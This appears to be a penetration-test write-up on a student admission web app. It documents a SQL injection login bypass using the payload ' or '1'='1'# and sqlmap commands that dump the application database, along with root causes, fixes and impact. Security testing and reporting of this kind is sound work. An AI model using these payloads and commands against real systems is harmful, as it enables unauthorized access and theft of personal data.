## Finding 1 – SQL Injection: Authentication Bypass

---

### Summary

The login form at `/index.php` passes the User ID field directly into a SQL query without sanitization. A crafted payload in the User ID field bypasses authentication entirely, granting access without valid credentials.

---

### Steps

**1. Identified client-side validation**

Entering `' or '1'='1'#` directly in the browser triggered a JavaScript alert:
> "User ID / password may contain only letters, numbers and . _ @ -"

This confirmed input validation exists only on the frontend — not the server.

**2. Intercepted the request with Burp Suite**

Configured Burp Suite as a proxy. Entered `admin` / `admin` in the login form and clicked Login. Burp intercepted the POST request to `/index.php` with body:
```
u_id=admin&u_ps=admin&u_sub=Login
```

**3. Injected the SQLi payload**

Edited the intercepted request body to:
```
u_id=' or '1'='1'#&u_ps=anything&u_sub=Login
```

**How it works:** The server builds a query like:
```sql
SELECT * FROM users WHERE u_id='$u_id' AND u_ps='$u_ps'
```
The payload transforms it to:
```sql
SELECT * FROM users WHERE u_id='' OR '1'='1'#' AND u_ps='...'
```
- `OR '1'='1'` makes the condition always true
- `#` comments out the password check
- The database returns the first user record

<img width="654" height="279" alt="image" src="https://github.com/user-attachments/assets/15d43bd6-ca72-459c-8bb9-366a231d5058" />

<img width="597" height="239" alt="image" src="https://github.com/user-attachments/assets/0acdc7d1-7d23-4a34-bbf9-92208483f7d9" />



**4. Forwarded the request**

Clicked Forward in Burp. The server redirected to `/homepageuser.php` — logged in as a valid student user (Archana Kumari) with no credentials.

<img width="1213" height="674" alt="image" src="https://github.com/user-attachments/assets/2b08e20f-e545-4e62-84f2-d80e319f2d88" />


---

### Root Cause

User input is concatenated directly into SQL queries. The fix is parameterized queries / prepared statements which treat input as data, never executable SQL.

---

### Impact

Any unauthenticated attacker can log in as any user in the database, gaining full access to their personal and admission records.


## Finding 2 – SQL Injection: Database Enumeration via sqlmap

**Date:** 2026-11-29
**Target:** `http://192.168.77.90/index.php`
**Vulnerability:** SQL Injection – Automated Exploitation

---

### Summary

The `u_id` parameter on the login form is exploitable by sqlmap for full database enumeration and data extraction. sqlmap confirmed the injection using four techniques and dumped the entire application database including plaintext student passwords.

---

### Steps

**1. Ran sqlmap against the login endpoint**

```bash
sqlmap -u "http://192.168.77.90/index.php" \
  --data="u_id=admin&u_ps=admin&u_sub=Login" \
  -p u_id --dbs --batch
```

**2. sqlmap confirmed injection — 4 techniques**

| Technique | Details |
|---|---|
| Boolean-based blind | OR NOT 2683=2683 |
| Error-based | MySQL FLOOR() error injection |
| Time-based blind | SLEEP(5) |
| UNION query | 47-column UNION |

**Server fingerprint:**
- OS: Linux Debian
- Web server: Apache 2.4.67, PHP
- DBMS: MySQL ≥ 5.0 (MariaDB fork)

**3. Listed databases**

```
[*] information_schema
[*] mysql
[*] oas        ← application database
[*] performance_schema
```

**4. Dumped the `oas` database**

```bash
sqlmap -u "http://192.168.77.90/index.php" \
  --data="u_id=admin&u_ps=admin&u_sub=Login" \
  -p u_id -D oas --dump --batch
```

**Table: `t_user_data` — 12 student records extracted:**

|
<img width="1195" height="314" alt="image" src="https://github.com/user-attachments/assets/1f5cfdc3-a23a-4fc5-bdbb-1bcaaa888caf" />

**Table: `t_status` — 12 application status records extracted**

**Note:** Passwords are stored in plaintext — no hashing applied.

---

### Root Cause

Same as Finding 1 — unsanitized input concatenated into SQL queries. sqlmap automates full database extraction, demonstrating the complete scope of data exposure from a single injectable parameter.

---

### Impact

Full read access to all student PII including names, dates of birth, mobile numbers, email addresses, and **plaintext passwords**. An attacker could use these credentials to log in as any student, or use the emails and passwords in credential stuffing attacks against other services.

